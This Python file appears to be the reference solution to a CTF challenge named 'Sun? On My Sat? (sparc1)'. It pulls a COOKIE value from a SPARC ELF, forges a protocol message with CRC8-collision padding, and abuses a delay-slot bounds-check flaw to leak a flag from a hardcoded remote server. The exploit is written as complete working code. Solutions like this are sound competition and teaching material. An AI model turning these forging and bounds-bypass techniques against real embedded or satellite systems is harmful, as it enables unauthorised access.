#!/usr/bin/env python3
"""参考解法：Sun? On My Sat? (sparc1)

不需要 pwntools/crcmod：
  - 从附件 test.elf 的符号表读 COOKIE 符号处的 4 字节（ELF32 大端）
  - 按官方协议构造带 CRC8 碰撞填充的 GetInfo(idx=3) 消息，利用 clipStrIdx 的
    annul 延迟分支缺陷让下标 3 通过检查，读出 flag。

用法：
  HS_HOST=119.45.187.186 HS_PORT=17220 HS_TOKEN=xxx HS_ELF=test.elf python solve_ref.py
"""
import os
import re
import socket
import struct
import sys
import time

POLY = 0x107


def crc8(data: bytes) -> int:
    crc = 0
    for b in data:
        crc ^= b
        for _ in range(8):
            if crc & 0x80:
                crc = ((crc << 1) ^ POLY) & 0xFF
            else:
                crc = (crc << 1) & 0xFF
    return crc


def elf32_symbol_bytes(path: str, name: str, count: int = 4) -> bytes:
    """极简 ELF32 大端符号读取：返回符号虚拟地址处的 count 字节。"""
    data = open(path, "rb").read()
    assert data[:4] == b"\x7fELF" and data[4] == 1 and data[5] == 2, "need ELF32 big-endian"
    e_shoff = struct.unpack_from(">I", data, 0x20)[0]
    e_shentsize = struct.unpack_from(">H", data, 0x2E)[0]
    e_shnum = struct.unpack_from(">H", data, 0x30)[0]
    secs = []
    for i in range(e_shnum):
        o = e_shoff + i * e_shentsize
        secs.append(struct.unpack_from(">IIIIIIIIII", data, o))
    # section: name,type,flags,addr,offset,size,link,info,addralign,entsize
    symtab = next(s for s in secs if s[1] == 2)  # SHT_SYMTAB
    strtab = secs[symtab[6]]
    for i in range(symtab[5] // 16):
        st_name, st_value = struct.unpack_from(">II", data, symtab[4] + i * 16)
        end = data.find(b"\x00", strtab[4] + st_name)
        nm = data[strtab[4] + st_name:end].decode("latin1")
        if nm == name:
            addr = st_value
            for s in secs:
                if s[1] != 8 and s[3] <= addr < s[3] + s[5]:
                    off = s[4] + (addr - s[3])
                    return data[off:off + count]
            raise ValueError("symbol addr not in any section")
    raise KeyError(name)


def make_msg(msg_id: int, cookie: bytes, parts, payload: bool = True) -> bytes:
    body = b"".join(bytes([len(p) + 1]) + p for p in parts)
    base = cookie + struct.pack(">H", msg_id) + body
    if not payload:
        cs = crc8(base)
        msg = b"\x0a\x00" + bytes([len(base)]) + bytes([cs]) + base
        return bytes([len(msg) + 1]) + msg
    target = 0x3
    tgt = target ^ crc8(base + b"\x00\x00")
    pad = b""
    for ii in range(0xFFFF):
        pad = struct.pack(">H", ii)
        if tgt == crc8(b"\x00" * len(base) + pad):
            break
    msg = b"\x0a\x00" + bytes([len(base) + len(pad)]) + bytes([target]) + base + pad
    return bytes([len(msg) + 1]) + msg


def solve(host: str, port: int, token: str, elf_path: str, timeout: float = 20.0) -> str:
    cookie = elf32_symbol_bytes(elf_path, "COOKIE", 4)
    msg = make_msg(1, cookie, [b"\x01\x00", b"\x02"], payload=True)
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(1.0)
    try:
        s.sendall(f"TEAM {token}\n".encode())
        deadline = time.time() + timeout
        sent = False
        buf = b""
        while time.time() < deadline:
            if not sent and time.time() > deadline - timeout + 1.5:
                s.sendall(msg.hex().encode() + b"\n")
                sent = True
            try:
                d = s.recv(4096)
                if not d:
                    break
                buf += d
            except socket.timeout:
                pass
            m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", buf)
            if m:
                return m.group(0).decode()
            if b"Connection Closed" in buf or b"Timeout" in buf:
                break
        m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", buf)
        return m.group(0).decode() if m else ""
    finally:
        s.close()


if __name__ == "__main__":
    host = os.getenv("HS_HOST", "119.45.187.186")
    port = int(os.getenv("HS_PORT", "17220"))
    token = os.getenv("HS_TOKEN", "")
    elf = os.getenv("HS_ELF", os.path.join(os.path.dirname(os.path.abspath(__file__)), "test.elf"))
    flag = solve(host, port, token, elf)
    print("FLAG:", flag)
    sys.exit(0 if flag else 1)
